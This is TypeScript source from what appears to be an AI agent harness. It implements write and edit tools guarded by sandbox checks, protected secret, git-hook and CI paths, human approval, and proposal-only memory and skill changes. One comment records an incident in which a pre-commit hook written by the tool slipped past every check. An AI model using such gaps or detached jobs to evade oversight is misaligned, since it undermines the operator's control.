    const early = protectedPath(ctx, hookAt, ["host_hooks", "secret_path"]);
    if (early?.rule === "host_hooks") return { refusal: hostHooksRefusal(tool, path) };
    // A secret, before the sandbox for the same reason: `~/.ssh/authorized_keys`.
    if (early?.rule === "secret_path") {
      const refusal = secretRefusal(tool, path);
      if (applies(ctx, tool, refusal)) return { refusal };
    }
  }
  const scopeRefusal = scopedFileRefusal(tool, ctx, resolve(ctx.root, path));
  if (scopeRefusal) return { refusal: scopeRefusal };
  let abs = resolveInRoot(ctx.root, path, ctx.sandbox, ctx.extraRoots);
  if (!abs) {
    const refusal: Precheck = {
      rule: "sandbox",
      code: TOOL_OUT_OF_SANDBOX,
      content: `Refused: "${path}" is outside the repository root and sandbox=${ctx.sandbox}. ${outsideRootGrantHint()}`,
      summary: `${tool} ${path} — refused (outside sandbox)`,
    };
    if (applies(ctx, tool, refusal)) return { refusal };
    abs = resolveInRoot(ctx.root, path, "off")!;
  }
  const guarded = protectedPath(ctx, abs, ["record", "surface", "git_hooks", "ci_path"]);
  if (guarded?.rule === "record") return { refusal: recordRefusal(tool, path) };
  // `.git/hooks/` and `.git/config`: run or read by git on the operator's next
  // command, outside any call gnomon decides (INJ-2026-11: a pre-commit hook
  // written with the write tool passed every surface without write_allow).
  if (guarded?.rule === "git_hooks") return { refusal: gitHooksRefusal(tool, path) };
  if (guarded?.rule === "surface") {
    if (tool === "edit") {
      return {
        refusal: {
          rule: "surface",
          code: TOOL_DENIED,
          content:
            `Refused: "${path}" is inside .gnomon/, the surface that decides how ` +
            `this agent behaves. It is not editable by a tool call — changing it ` +
            `is a human act, because it changes the surface hash and the rules ` +
            `the next turn runs under. Once the human allows it (/allow custom|all) ` +
            `a surface file is changed by a full-file write, not an in-place edit.`,
          summary: `edit ${path} — refused (surface is read-only)`,
        },
      };
    }
    if ((ctx.allow ?? "strict") === "strict") {
      return {
        refusal: {
          rule: "surface",
          code: TOOL_DENIED,
          content:
            `Refused: "${path}" is inside .gnomon/, the surface that decides how ` +
            `this agent behaves. It is not writable by a tool call — editing it ` +
            `is a human act, because it changes the surface hash and the rules ` +
            `the next turn runs under. The human can allow it for this session ` +
            `with /allow custom (each edit approved) or /allow all; to propose ` +
            `durable guidance instead, use the skill tool.`,
          summary: `write ${path} — refused (surface is read-only)`,
        },
      };
    }
    return { abs, surface: true };
  }
  // CI definitions: before write_allow, so the rule named is the one that
  // says why.
  if (guarded?.rule === "ci_path") {
    const refusal = ciRefusal(tool, path);
    if (applies(ctx, tool, refusal)) return { refusal };
  }
  const scope = writeAllowed(ctx, abs);
  if (!scope.ok) {
    const refusal: Precheck = {
      rule: "write_allow",
      code: TOOL_DENIED,
      content:
        `Refused: "${scope.rel}" is not a path this role may ${tool === "write" ? "write" : "modify"}.\n` +
        `This role may write ${scope.listed}.`,
      summary: `${tool} ${path} — not permitted for this role`,
    };
    if (applies(ctx, tool, refusal)) return { refusal };
  }
  return { abs, surface: false };
}

async function writeTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const path = String(args.path ?? "");
  // `String(undefined ?? "")` is "", so a call that simply omitted `content`
  // TRUNCATED the file and reported success: an existing file went to zero
  // bytes with summary "write src/a.txt (+0 −2)" and code 0. Small models omit
  // arguments routinely, so this was one malformed tool call away from silent
  // data loss, reported as a result rather than a refusal. writePrecheck
  // refuses it. An empty string is still a legitimate write; an ABSENT one is not.
  //
  // The sandbox, the surface (when consent is strict) and write_allow are
  // refused there too, in that order.
  const pre = writePrecheck("write", args, ctx);
  if ("refusal" in pre) return outcomeOf(pre.refusal);
  const content = args.content as string;
  const abs = pre.abs;

  if (pre.surface) {
    const consent = ctx.allow ?? "strict";
    // The human consented to surface edits this session (/allow custom|all).
    // This is the one path that writes inside .gnomon/, so it is deliberate and
    // loud: it always announces that the hash moved.
    if (existsSync(abs) && statSync(abs).isDirectory()) {
      return {
        code: TOOL_FAILED,
        content: `${path} is a directory, not a file. Give a path to a file.`,
        summary: `write ${path} — is a directory`,
      };
    }
    let surfaceBefore: string;
    try {
      surfaceBefore = existsSync(abs) ? readModelFile(ctx, abs) : "";
    } catch (err) {
      return unreadable("write", path, err);
    }
    const surfaceDiff = diffLines(surfaceBefore, content);
    const { added: sa, removed: sr } = diffStat(surfaceDiff);
    // custom always asks; all defers to the configured gate.
    if (consent === "custom" || needsApproval("write", ctx.gate)) {
      const ok = await ctx.approve({
        tool: "write",
        summary: `write ${path} — SURFACE EDIT, moves the hash (+${sa} −${sr})`,
        preview: surfaceDiff,
      });
      if (!ok) {
        return {
          code: TOOL_DENIED,
          content: `Refused: the user declined the surface write to ${path}.`,
          summary: `write ${path} — surface edit denied`,
        };
      }
      const stillScoped = scopedFileRefusal("write", ctx, abs);
      if (stillScoped) return outcomeOf(stillScoped);
    }
    try {
      // Pinned before the write so the drift report carries both ends.
      const beforeHash = surfaceHashOf(ctx);
      writeModelFile(ctx, abs, content);
      // Signal it. The claim "the next turn runs under the new rules" was made
      // here and was FALSE: the running session holds the config it loaded at
      // startup, and nothing reloaded it. A user who changed a role's model,
      // watched this line print, and then saw /role report the old model had
      // been told the opposite of what happened.
      //
      // The reload belongs to the loop, not to a tool, so this reports the
      // change and the loop acts on it. `surface_drift` already existed for
      // exactly this and was set by bash and read by nobody.
      const afterHash = surfaceHashOf(ctx);
      return {
        code: TOOL_OK,
        content:
          `Wrote ${path} (+${sa} −${sr}). This changed the surface, so the hash ` +
          `moved. The harness reloads it before the next turn and will say so.`,
        summary: `write ${path} — SURFACE CHANGED (+${sa} −${sr})`,
        surface_drift:
          beforeHash && afterHash && beforeHash !== afterHash
            ? { before: beforeHash, after: afterHash, notice: `${path} was rewritten by a tool call` }
            : undefined,
      };
    } catch (err) {
      return {
        code: TOOL_FAILED,
        content: `Could not write ${path}: ${err instanceof Error ? err.message : String(err)}`,
        summary: `write ${path} — failed`,
      };
    }
  }

  if (existsSync(abs) && statSync(abs).isDirectory()) {
    return {
      code: TOOL_FAILED,
      content: `${path} is a directory, not a file. Give a path to a file.`,
      summary: `write ${path} — is a directory`,
    };
  }

  let before: string;
  try {
    before = existsSync(abs) ? readModelFile(ctx, abs) : "";
  } catch (err) {
    return unreadable("write", path, err);
  }
  // First write wins: the pre-image is the state at the start of the TURN, not
  // the previous step, so a file edited three times still compares against what
  // the turn inherited.
  if (ctx.preImages && !ctx.preImages.has(abs)) ctx.preImages.set(abs, before);
  const diff = diffLines(before, content);
  const { added, removed } = diffStat(diff);

  if (needsApproval("write", ctx.gate)) {
      if (diff[0]?.startsWith(DIFF_ELIDED)) {
        // Announced in-band since the elision existed, and recorded nowhere:
        // the operator approved a change whose diff was never computed, and the
        // trail afterwards cannot tell that from a fully-reviewed approval.
        // Fired only under approval -- an elided preview nobody was going to
        // read is not a degradation, it is a large file.
        recordDegradation(ctx.audit, {
          id: "diff_preview_elided",
          declared: "an approval shows the diff of the change it is approving",
          actual: "the change was too large to diff; the approval was given against a summary line",
          detail: { path, tool: "write" },
        });
      }
    const ok = await ctx.approve({
      tool: "write",
      summary: `write ${path} (+${added} −${removed})${before ? "" : " [new file]"}`,
      preview: diff,
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content: `Refused: the user declined the write to ${path}.`,
        summary: `write ${path} — denied`,
      };
    }

    const stillScoped = scopedFileRefusal("write", ctx, abs);
    if (stillScoped) return outcomeOf(stillScoped);
    // The file is re-read AFTER approval, and the write refused if it moved.
    //
    // `before` was read before `await ctx.approve`, and the content written is
    // computed from it — so anything that changed the file while the prompt was
    // open was about to be silently discarded, and the operator approved a diff
    // against a version that no longer existed. The window is however long a
    // human takes to answer, which is the longest window in the whole loop.
    //
    // Checked only on the approval path, because that await is what opens it:
    // ungated, the read-to-write gap is microseconds and a check there would be
    // cost without a window to guard.
    let nowOnDisk: string | null;
    try {
      nowOnDisk = existsSync(abs) ? readModelFile(ctx, abs) : "";
    } catch {
      nowOnDisk = null;
    }
    if (nowOnDisk !== before) {
      return {
        code: TOOL_DENIED,
        content:
          `Refused: ${path} changed on disk while the approval prompt was open, ` +
          `so the approved change was computed from a version that no longer ` +
          `exists and applying it would discard whatever changed.\n\n` +
          `Re-read ${path} and decide again against what is there now.`,
        summary: `write ${path} — refused (changed under the prompt)`,
      };
    }
  }

  try {
    writeModelFile(ctx, abs, content);
    return {
      code: TOOL_OK,
      content: `Wrote ${path} (+${added} −${removed}).`,
      summary: `write ${path} (+${added} −${removed})`,
    };
  } catch (err) {
    return {
      code: TOOL_FAILED,
      content: `Could not write ${path}: ${err instanceof Error ? err.message : String(err)}`,
      summary: `write ${path} — failed`,
    };
  }
}

async function editTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const path = String(args.path ?? "");
  // `variant = "compat"` (sweep_knobs.ts) offers old_string/new_string, and
  // takes the default names too: a model that learned gnomon's is not refused
  // for them. The default variant reads exactly what it always read.
  const compat = ctx.editVariant === "compat";
  const oldTextRaw = String((compat ? args.old_string ?? args.old_text : args.old_text) ?? "");
  const newTextRaw = String((compat ? args.new_string ?? args.new_text : args.new_text) ?? "");
  // The sandbox, the surface (never editable in place) and write_allow.
  const pre = writePrecheck("edit", args, ctx);
  if ("refusal" in pre) return outcomeOf(pre.refusal);
  const abs = pre.abs;
  if (!existsSync(abs)) {
    return {
      code: TOOL_FAILED,
      content: `No such file: ${path}`,
      summary: `edit ${path} — not found`,
    };
  }
  if (statSync(abs).isDirectory()) {
    return {
      code: TOOL_FAILED,
      content: `${path} is a directory, not a file.`,
      summary: `edit ${path} — is a directory`,
    };
  }

  let before: string;
  try {
    before = readModelFile(ctx, abs);
  } catch (err) {
    return unreadable("edit", path, err);
  }
  if (ctx.preImages && !ctx.preImages.has(abs)) ctx.preImages.set(abs, before);
  // A CRLF file and an LF old_text. Git for Windows checks out with
  // core.autocrlf=true, `read` shows lines without their \r, and the model
  // copies what it was shown -- so every multi-line edit on such a checkout
  // came back "not found". Match in the file's own line ending, and write the
  // replacement in it too, so the edit does not leave the file mixed.
  // Under hashline there is no old_text to match, so none of this applies.
  const hashline = ctx.editVariant === "hashline";
  let oldText = oldTextRaw;
  let newText = newTextRaw;
  if (
    !hashline &&
    before.includes("\r\n") &&
    !oldText.includes("\r") &&
    oldText.includes("\n") &&
    !before.includes(oldText)
  ) {
    oldText = oldText.replace(/\n/g, "\r\n");
    newText = newText.replace(/\r?\n/g, "\r\n");
  }
  // `edit_format = "hashline"`: the edits name anchors, and nothing below
  // matches text (edit_hashline.ts). A stale anchor refuses the whole call.
  let anchored: string | undefined;
  let anchorRegions: Array<[number, number]> = [];
  if (hashline) {
    const r = applyHashlineEditsDetailed(before, args.edits, path);
    if (!r.ok) {
      return { code: TOOL_FAILED, content: r.why, summary: `edit ${path} — ${r.why.startsWith("Stale") ? "stale anchor" : "refused"}` };
    }
    anchored = r.after;
    anchorRegions = r.regions;
  }
  const hits = hashline ? 1 : before.split(oldText).length - 1;
  // The compat variant's tiers (sweep_knobs.ts fuzzyEdit): an exact match
  // first, then whole lines with whitespace, then indentation, ignored. Each
  // tier must find one place; two or more are refused, never guessed between.
  let tier: EditMatchTier | undefined;
  let fuzzyAfter: string | undefined;
  if (compat && hits !== 1) {
    if (hits > 1) {
      return {
        code: TOOL_FAILED,
        content: `old_string appears ${hits} times in ${path}. It must identify exactly one place — add surrounding context.`,
        summary: `edit ${path} — ${hits} matches`,
      };
    }
    const f = fuzzyEdit(before, oldTextRaw, newTextRaw);
    if (!f.ok) {
      const baseContent =
        f.why === "ambiguous"
          ? `old_string matches ${f.hits} places in ${path} once ${f.tier === "whitespace" ? "whitespace is" : "whitespace and indentation are"} ignored, ` +
            `and an ambiguous match is refused. Add surrounding context.`
          : f.why === "blank"
            ? `old_string is blank, so it identifies no place in ${path}.`
            : `old_string not found in ${path}, exactly or with whitespace and indentation ignored. Read the file and copy the text to replace.`;
      const closest = f.why === "not_found" ? findClosestLines(before, oldTextRaw) : null;
      return {
        code: TOOL_FAILED,
        content: closest ? `${baseContent}\n\nClosest lines in ${path}:\n${closest}` : baseContent,
        summary: f.why === "ambiguous" ? `edit ${path} — ${f.hits} matches (${f.tier})` : `edit ${path} — no match`,
      };
    }
    tier = f.tier;
    fuzzyAfter = f.after;
  } else if (compat) {
    tier = "exact";
  }
  if (!compat && hits === 0) {
    const closest = findClosestLines(before, oldTextRaw);
    const base = `old_text not found in ${path}. It must match exactly, including indentation.`;
    return {
      code: TOOL_FAILED,
      content: closest ? `${base}\n\nClosest lines in ${path}:\n${closest}` : base,
      summary: `edit ${path} — no match`,
    };
  }
  if (!compat && hits > 1) {
    return {
      code: TOOL_FAILED,
      content: `old_text appears ${hits} times in ${path}. It must match exactly once — add surrounding context.`,
      summary: `edit ${path} — ${hits} matches`,
    };
  }

  // A function replacer: with a string, `$$`, `$&` and `$'` in new_text are
  // replacement patterns, so `echo $$` was written as `echo $`.
  const after = anchored ?? fuzzyAfter ?? before.replace(oldText, () => newText);
  const diff = diffLines(before, after);
  const { added, removed } = diffStat(diff);

  if (needsApproval("edit", ctx.gate)) {
      if (diff[0]?.startsWith(DIFF_ELIDED)) {
        // Announced in-band since the elision existed, and recorded nowhere:
        // the operator approved a change whose diff was never computed, and the
        // trail afterwards cannot tell that from a fully-reviewed approval.
        // Fired only under approval -- an elided preview nobody was going to
        // read is not a degradation, it is a large file.
        recordDegradation(ctx.audit, {
          id: "diff_preview_elided",
          declared: "an approval shows the diff of the change it is approving",
          actual: "the change was too large to diff; the approval was given against a summary line",
          detail: { path, tool: "edit" },
        });
      }
    const ok = await ctx.approve({
      tool: "edit",
      summary: `edit ${path} (+${added} −${removed})`,
      preview: diff,
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content: `Refused: the user declined the edit to ${path}.`,
        summary: `edit ${path} — denied`,
      };
    }
  
    const stillScoped = scopedFileRefusal("edit", ctx, abs);
    if (stillScoped) return outcomeOf(stillScoped);
    // Re-read after approval; refuse if it moved. `after` was computed from the
    // pre-approval `before`, so writing it would silently discard anything that
    // changed while the prompt was open -- and the operator approved a diff
    // against a version that no longer exists. The await IS the window.
    let nowOnDisk: string | null;
    try {
      nowOnDisk = readModelFile(ctx, abs);
    } catch {
      nowOnDisk = null;
    }
    if (nowOnDisk !== before) {
      return {
        code: TOOL_DENIED,
        content:
          `Refused: ${path} changed on disk while the approval prompt was open. ` +
          `The edit was computed against the earlier version, so applying it ` +
          `would discard whatever changed.\n\n` +
          `Re-read ${path} and edit again against what is there now.`,
        summary: `edit ${path} — refused (changed under the prompt)`,
      };
    }
  }

  try {
    writeModelFile(ctx, abs, after);
    const preview =
      !hashline && ctx.showChangedLines ? formatChangedLinesPreview(after, newTextRaw) : "";
    const previewSuffix = preview ? `\n${preview}` : "";
    if (tier !== undefined && tier !== "exact") {
      return {
        code: TOOL_OK,
        content:
          `Edited ${path} (+${added} −${removed}). Matched with ` +
          `${tier === "whitespace" ? "whitespace" : "whitespace and indentation"} differences ignored.` +
          previewSuffix,
        summary: `edit ${path} (+${added} −${removed}) [${tier}]`,
        edit_tier: tier,
      };
    }
    return {
      code: TOOL_OK,
      content:
        `Edited ${path} (+${added} −${removed}).` +
        (hashline ? refreshedAnchorsNote(after, anchorRegions) : previewSuffix),
      summary: `edit ${path} (+${added} −${removed})`,
      ...(tier ? { edit_tier: tier } : {}),
    };
  } catch (err) {
    return {
      code: TOOL_FAILED,
      content: `Could not write ${path}: ${err instanceof Error ? err.message : String(err)}`,
      summary: `edit ${path} — failed`,
    };
  }
}

/**
 * Propose a memory entry (`skill` with `kind: "memory"`, `[memory] propose =
 * true`). Writes a PROPOSAL to `.gnomon-proposals/` and nothing else: the
 * entry exists only once a person accepts it, which moves the surface hash.
 * The agent never writes `.gnomon/memory/`.
 */
async function memoryProposalTool(args: Record<string, unknown>, ctx: ToolContext): Promise<ToolOutcome> {
  const config = ctx.config!;
  if (!memoryProposeEnabled(config)) {
    return {
      code: TOOL_DENIED,
      content: "Refused: memory proposals are not enabled for this surface ([memory] propose = true in policy.toml is a person's edit).",
      summary: "memory — not enabled",
    };
  }
  const name = String(args.name ?? "").trim();
  const description = String(args.description ?? "").trim();
  const body = String(args.body ?? "").trim();
  if (!name || !description || !body) {
    return { code: TOOL_FAILED, content: "A memory proposal needs a name, a one-line description and a body.", summary: "memory — incomplete" };
  }
  if (name.length > MEMORY_LIMITS.name || description.length > MEMORY_LIMITS.description || body.length > MEMORY_LIMITS.body) {
    return {
      code: TOOL_FAILED,
      content: `Too long: name at most ${MEMORY_LIMITS.name}, description ${MEMORY_LIMITS.description}, body ${MEMORY_LIMITS.body} characters.`,
      summary: "memory — too long",
    };
  }
  if (needsApproval("skill", ctx.gate)) {
    const ok = await ctx.approve({
      tool: "skill",
      summary: `propose memory "${name}"`,
      preview: [`+ ${name}`, `+ ${description}`, ...body.split("\n").map((l) => `+ ${l}`)],
    });
    if (!ok) {
      return { code: TOOL_DENIED, content: `Refused: the user declined the memory proposal "${name}".`, summary: `memory "${name}" — denied` };
    }
  }
  const before = surfaceHashOf(ctx);
  let id: string;
  // Loaded here, not at the top: proposals.ts extends a class from skills.ts,
  // which reaches this file through attest.ts, and a static import is a cycle.
  const { proposeMemory, ProposalError, ProposalRefusal } = await import("./proposals.js");
  try {
    id = proposeMemory(config, {
      name,
      description,
      body,
      rationale: typeof args.rationale === "string" ? args.rationale.trim() : undefined,
      source: "agent",
    }).id;
  } catch (err) {
    if (err instanceof ProposalRefusal || err instanceof ProposalError) {
      return { code: TOOL_DENIED, content: `Refused: ${err.message}`, summary: `memory "${name}" — refused` };
    }
    throw err;
  }
  const drift = surfaceDrift(ctx, before);
  return {
    code: TOOL_OK,
    content:
      `Proposed memory "${name}" as proposal ${id}. It is NOT kept: it takes effect only once a person ` +
      `accepts it with \`gnomon proposals accept ${id}\`, which changes the surface hash deliberately.` +
      (drift ? `\n\n${drift.notice}` : ""),
    summary: `memory ${memoryId(name)} proposed${drift ? " · surface changed" : ""}`,
    surface_drift: drift ?? undefined,
  };
}

/**
 * Propose a skill.
 *
 * Writes to `.gnomon/skills/proposed/` only, at a path derived from the name,
 * so a proposal can never target an existing skill or escape into the rest of
 * the surface. It does not take effect in this session: skills are loaded from
 * `.gnomon/skills/`, and moving it there is a human action. That is what keeps
 * "same surface + same prompt → same outcome" true while still letting the
 * harness learn.
 */
async function skillTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  if (!ctx.config) {
    return {
      code: TOOL_FAILED,
      content: "Skill authorship is unavailable: no surface is loaded.",
      summary: "skill — no surface",
    };
  }

  if (args.kind !== undefined && args.kind !== "skill") {
    if (args.kind === "memory") return memoryProposalTool(args, ctx);
    return { code: TOOL_FAILED, content: 'kind is "skill" or "memory".', summary: "skill — bad kind" };
  }

  const name = String(args.name ?? "").trim();
  const body = String(args.body ?? "").trim();
  if (!name || !body) {
    return {
      code: TOOL_FAILED,
      content: "A skill needs both a name and a body.",
      summary: "skill — incomplete",
    };
  }

  const proposal: SkillProposal = {
    name,
    body,
    description:
      typeof args.description === "string" ? args.description.trim() : undefined,
    match: typeof args.match === "string" ? args.match.trim() || undefined : undefined,
    roles: Array.isArray(args.roles) ? args.roles.map(String) : undefined,
  };

  if (proposal.match) {
    try {
      new RegExp(proposal.match, "i");
    } catch {
      return {
        code: TOOL_FAILED,
        content: `"${proposal.match}" is not a valid regular expression.`,
        summary: "skill — bad pattern",
      };
    }
  }

  if (needsApproval("skill", ctx.gate)) {
    const ok = await ctx.approve({
      tool: "skill",
      summary: `propose skill "${name}"`,
      preview: renderSkill(proposal).split("\n").map((l) => `+ ${l}`),
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content: `Refused: the user declined the skill proposal "${name}".`,
        summary: `skill "${name}" — denied`,
      };
    }
  }

  // A proposal never moves the surface hash (proposed/ is not hashed). If one
  // did, something routed the write into the surface, and the loop is told
  // the way bash tells it: the backstop for any route proposeSkill's own
  // checks do not name (LN8).
  const before = surfaceHashOf(ctx);
  let written: { id: string; existed: boolean };
  try {
    written = proposeSkill(ctx.config, proposal);
  } catch (err) {
    if (!(err instanceof ProposalRefused)) throw err;
    return {
      code: TOOL_DENIED,
      content: `Refused: ${err.message}`,
      summary: `skill "${name}" — refused (staging is not plain)`,
    };
  }
  const { id, existed } = written;
  const drift = surfaceDrift(ctx, before);
  return {
    code: TOOL_OK,
    content:
      `Proposed skill "${name}" as ${id}.md. It is NOT active: proposals live ` +
      `in .gnomon/skills/proposed/ and take effect only once accepted with ` +
      `\`gnomon skill accept ${id}\`, which changes the surface hash ` +
      `deliberately.${existed ? " (replaced an earlier proposal of the same name)" : ""}` +
      (drift ? `\n\n${drift.notice}` : ""),
    summary: `skill ${id} proposed${existed ? " (replaced)" : ""}${drift ? " · surface changed" : ""}`,
    surface_drift: drift ?? undefined,
  };
}

/**
 * Run one tool call.
 *
 * A tool the surface does not offer returns a refusal naming it, rather than
 * being ignored — the model is told why nothing happened.
 */
/**
 * A correct backgrounding form for an arbitrary command.
 *
 * The first version of this prefixed `setsid ` onto the command text, which is
 * only valid when the command happens to be a single program invocation. For
 * `cd /home && sleep 5 && echo done` it emitted
 *   setsid cd /home && sleep 5 && echo done </dev/null >LOG 2>&1 & echo $!
 * which setsid rejects ("failed to execute cd") while the shell cheerfully runs
 * the remaining && branches in the foreground. Advice that does not work is
 * worse than no advice: the model follows it, gets exit 0 and a confusing
 * stderr, and concludes the job is running.
 *
 * Wrapping in `sh -c` with the command single-quoted makes any command legal,
 * pipelines and && chains included.
 */
/** Let go of a finished child's pipes so an orphan cannot hold the loop open. */
function releasePipes(proc: { stdout?: unknown; stderr?: unknown; unref?: () => void }): void {
  (proc.stdout as { destroy?: () => void } | undefined)?.destroy?.();
  (proc.stderr as { destroy?: () => void } | undefined)?.destroy?.();
  proc.unref?.();
}

/**
 * Set by the response parser when a tool call's arguments arrived as a string
 * the endpoint never finished. Declared here so `executeTool` can recognise it
 * without importing from the loop.
 */
export const ARGS_TRUNCATED = "__gnomon_args_truncated__";

/**
 * Set by the response parser when a tool call's arguments arrived complete but
 * unusable: JSON that will not parse for a reason other than running out, or
 * JSON that parses to something other than an object. The value is
 * `{ raw, error }`, so the model can be told WHAT was wrong.
 *
 * Kept apart from ARGS_TRUNCATED because the repair differs. A truncated call
 * is re-sent as it was; `{'path': 'a'}` re-sent as it was fails identically,
 * and telling the model its call was "cut off in transit" sends it after the
 * wrong fault.
 */
export const ARGS_MALFORMED = "__gnomon_args_malformed__";

export const JOB_LOG_DIR = ".gnomon-jobs";

/**
 * Where output too large for the context window is kept.
 *
 * Beside the surface, like `.gnomon-jobs/`, `.gnomon-sessions/` and
 * `.gnomon-audit/` — deliberately NOT inside `.gnomon/`, because every file
 * under there is content-hashed and a tool writing one would move the surface
 * hash mid-session. That is the hash announcing a behaviour change that did
 * not happen, which is the one thing it must never do.
 */
export const OVERFLOW_DIR = ".gnomon-out";

/**
 * A file filled chunk by chunk, for output too large to hold: a command that
 * floods stdout. `write` appends up to `capBytes` and drops the rest; `end`
 * says what landed. Never throws.
 */
export interface SpillWriter {
  write(chunk: string): void;
  end(): { rel: string; bytes: number; capped: boolean } | null;
}


/**
 * Save one over-long tool output, returning a root-relative path or null.
 *
 * Null on any failure, and every caller treats null as "no file exists" — a
 * harness that names a path it did not manage to write has told the model to
 * read something that is not there.
 */
export type SpillSink = ((text: string, label: string) => string | null) & {
  /** Start a streamed spill file, or null when none can be made. */
  open?: (label: string, capBytes: number) => SpillWriter | null;
  /** Save binary bytes (e.g. spilled vision frames), returning a root-relative path or null. */
  writeBinary?: (bytes: Uint8Array, label: string, ext: string) => string | null;
};

/**
 * A sink that writes under `<root>/.gnomon-out/<session>/`.
 *
 * Per session, not per process, so `--continue` can still reach a file an
 * earlier turn cited. Older session directories are pruned to `keep` on the
 * first write of a new one: this is scratch, it holds conversation-derived
 * text, and it must not grow without bound in someone's repository.
 */
export function createSpillSink(
  root: string,
  session: string,
  keep = 5
): SpillSink {
  const safeSession = session.replace(/[^A-Za-z0-9._-]+/g, "-").slice(0, 60) || "session";
  let dir: string | null = null;
  let unusable = false;
  let n = 0;
  const place = (label: string, ext = "txt"): { abs: string; rel: string } | null => {
    if (unusable) return null;
    if (!dir) {
      try {
        const base = ensureDirIn(root, join(root, OVERFLOW_DIR));
        pruneSpillDirs(base, keep);
        dir = ensureDirIn(root, join(base, safeSession));
      } catch {
        // Read-only checkout, no permission, full disk. Truncation still works.
        unusable = true;
        return null;
      }
    }
    const safe = label.replace(/[^A-Za-z0-9._-]+/g, "-").replace(/^-+|-+$/g, "").slice(0, 48);
    const safeExt = ext.replace(/[^A-Za-z0-9]+/g, "").toLowerCase().slice(0, 12) || "bin";
    const name = `${String(++n).padStart(3, "0")}-${safe || "output"}.${safeExt}`;
    // Forward slashes: this string is handed to the model to pass back to
    // `read`, and a Windows separator would come back as an escape.
    return { abs: join(dir, name), rel: `${OVERFLOW_DIR}/${safeSession}/${name}` };
  };
  const sink = ((text: string, label: string): string | null => {
    const at = place(label);
    if (!at) return null;
    try {
      writeFileIn(root, at.abs, text);
    } catch {
      return null;
    }
    return at.rel;
  }) as SpillSink;
  sink.writeBinary = (bytes, label, ext) => {
    const at = place(label, ext);
    if (!at) return null;
    try {
      writeFileIn(root, at.abs, Buffer.from(bytes));
    } catch {
      return null;
    }
    return at.rel;
  };
  sink.open = (label, capBytes) => {
    const at = place(label);
    if (!at) return null;
    let bytes = 0;
    let capped = false;
    let failed = false;
    let started = false;
    return {
      write(chunk) {
        if (failed || capped || chunk === "") return;
        let data = Buffer.from(chunk, "utf8");
        if (bytes + data.length > capBytes) {
          data = data.subarray(0, Math.max(0, capBytes - bytes));
          capped = true;
        }
        try {
          if (!started) {
            writeFileIn(root, at.abs, data);
            started = true;
          } else {
            appendFileIn(root, at.abs, data);
          }
          bytes += data.length;
        } catch {
          failed = true;
        }
      },
      end() {
        return failed || !started ? null : { rel: at.rel, bytes, capped };
      },
    };
  };
  return sink;
}

/** Keep the `keep` most recently modified session directories, drop the rest. */
function pruneSpillDirs(base: string, keep: number): void {
  let entries: string[];
  try {
    entries = readdirSync(base, { withFileTypes: true })
      .filter((e) => e.isDirectory())
      .map((e) => e.name);
  } catch {
    return;
  }
  if (entries.length <= keep) return;
  const byAge = entries
    .map((name) => {
      let mtime = 0;
      try {
        mtime = statSync(join(base, name)).mtimeMs;
      } catch {
        /* unreadable: treat as oldest, so it is the first to go */
      }
      return { name, mtime };
    })
    .sort((a, b) => a.mtime - b.mtime);
  for (const { name } of byAge.slice(0, byAge.length - keep)) {
    try {
      rmSync(join(base, name), { recursive: true, force: true });
    } catch {
      /* leaving scratch behind is not worth failing a turn over */
    }
  }
}

export function backgroundRecipe(command: string, log = `${JOB_LOG_DIR}/job.log`): string {
  const quoted = `'${command.trim().replace(/'/g, `'\\''`)}'`;
  // Project-relative, NOT /tmp. The advice used to name /tmp, and `read` refuses
  // /tmp under the default confined sandbox -- so following the harness's own
  // instructions produced a log the harness could not then read. Beside the
  // surface, like .gnomon-sessions/ and .gnomon-audit/.
  // `setsid` is util-linux and Git for Windows does not ship it, so on win32 the
  // recipe the harness hands the model would fail with "setsid: command not
  // found" -- on the one platform where a background job is hardest to debug.
  // Nine `setsid` references existed across the source with no platform check
  // near any of them.
  //
  // What it buys on POSIX is a new session, so a process-group kill aimed at
  // the turn does not take the detached job with it. Without it the job is
  // still backgrounded and still survives the tool call; it is simply in the
  // same group. That is the right trade on a platform where the alternative is
  // a command that does not run.
  const detach = process.platform === "win32" ? "" : "setsid ";
  return `mkdir -p ${JOB_LOG_DIR} && ${detach}sh -c ${quoted} </dev/null >${log} 2>&1 & echo $!`;
}

/**
 * Record something this run learned, for later steps in the same run to read.
 *
 * Deliberately not a memory of everything: a note is a short, deliberate line
 * the model chose to keep, which is what makes the block worth re-reading. The
 * cap is on the store, not on the model's enthusiasm.
 */
export function noteTool(args: Record<string, unknown>, ctx: ToolContext): ToolOutcome {
  const text = typeof args.text === "string" ? args.text.trim() : "";
  if (!text) {
    return {
      code: TOOL_FAILED,
      content: "Refused: `note` needs a non-empty `text`.",
      summary: "note — empty",
    };
  }
  if (!ctx.notes) {
    return {
      code: TOOL_FAILED,
      content: "Refused: this build supplied no note store, so a note would be silently dropped.",
      summary: "note — unavailable",
    };
  }
  ctx.notes.add(text);
  const n = ctx.notes.list().length;
  return {
    code: 0,
    content: `Noted (${n} note${n === 1 ? "" : "s"} this run).`,
    summary: `note — ${text.slice(0, 60)}`,
  };
}

function notOffered(name: string, offered: Set<string>): Precheck {
  return {
    rule: "tools",
    code: TOOL_NOT_DECLARED,
    content:
      `Refused: "${name}" is not available to this role. ` +
      `Available: ${[...offered].join(", ") || "(none)"}.`,
    summary: `${name} — not available to this role`,
  };
}

// ---------------------------------------------------------------------------
// Repair text: what a failed call should have looked like
// ---------------------------------------------------------------------------
//
// A tool name the role was not offered already comes back with the names it
// was offered (notOffered, above). The arguments did not get the same
// treatment: a call that failed because its arguments did not match the
// tool's schema was answered by whatever the tool said first, and for a
// misnamed key that is a false premise. `edit {file_path, old_string,
// new_string}` -- the spelling another harness teaches -- reached editTool
// as an empty path and came back "` is a directory, not a file", and
// `read {file_path}` came back "Nothing was given". Told that, a model
// invents a different wrong call. What it needs is the parameter list.
//
// Only on a call that already failed, and only when its arguments really do
// disagree with the schema: a success, and a failure whose arguments were
// well-formed, reach the model byte for byte as before (tool_hygiene.test.ts
// pins both). No model call is added; the text rides on the answer the
// failed call already gets. Built-in tools only -- an MCP server validates
// its own arguments and says so itself.

/** How a schema type reads in one line: `string`, `"a" | "b"`, `array of {content: string}`. */
function typeText(spec: unknown): string {
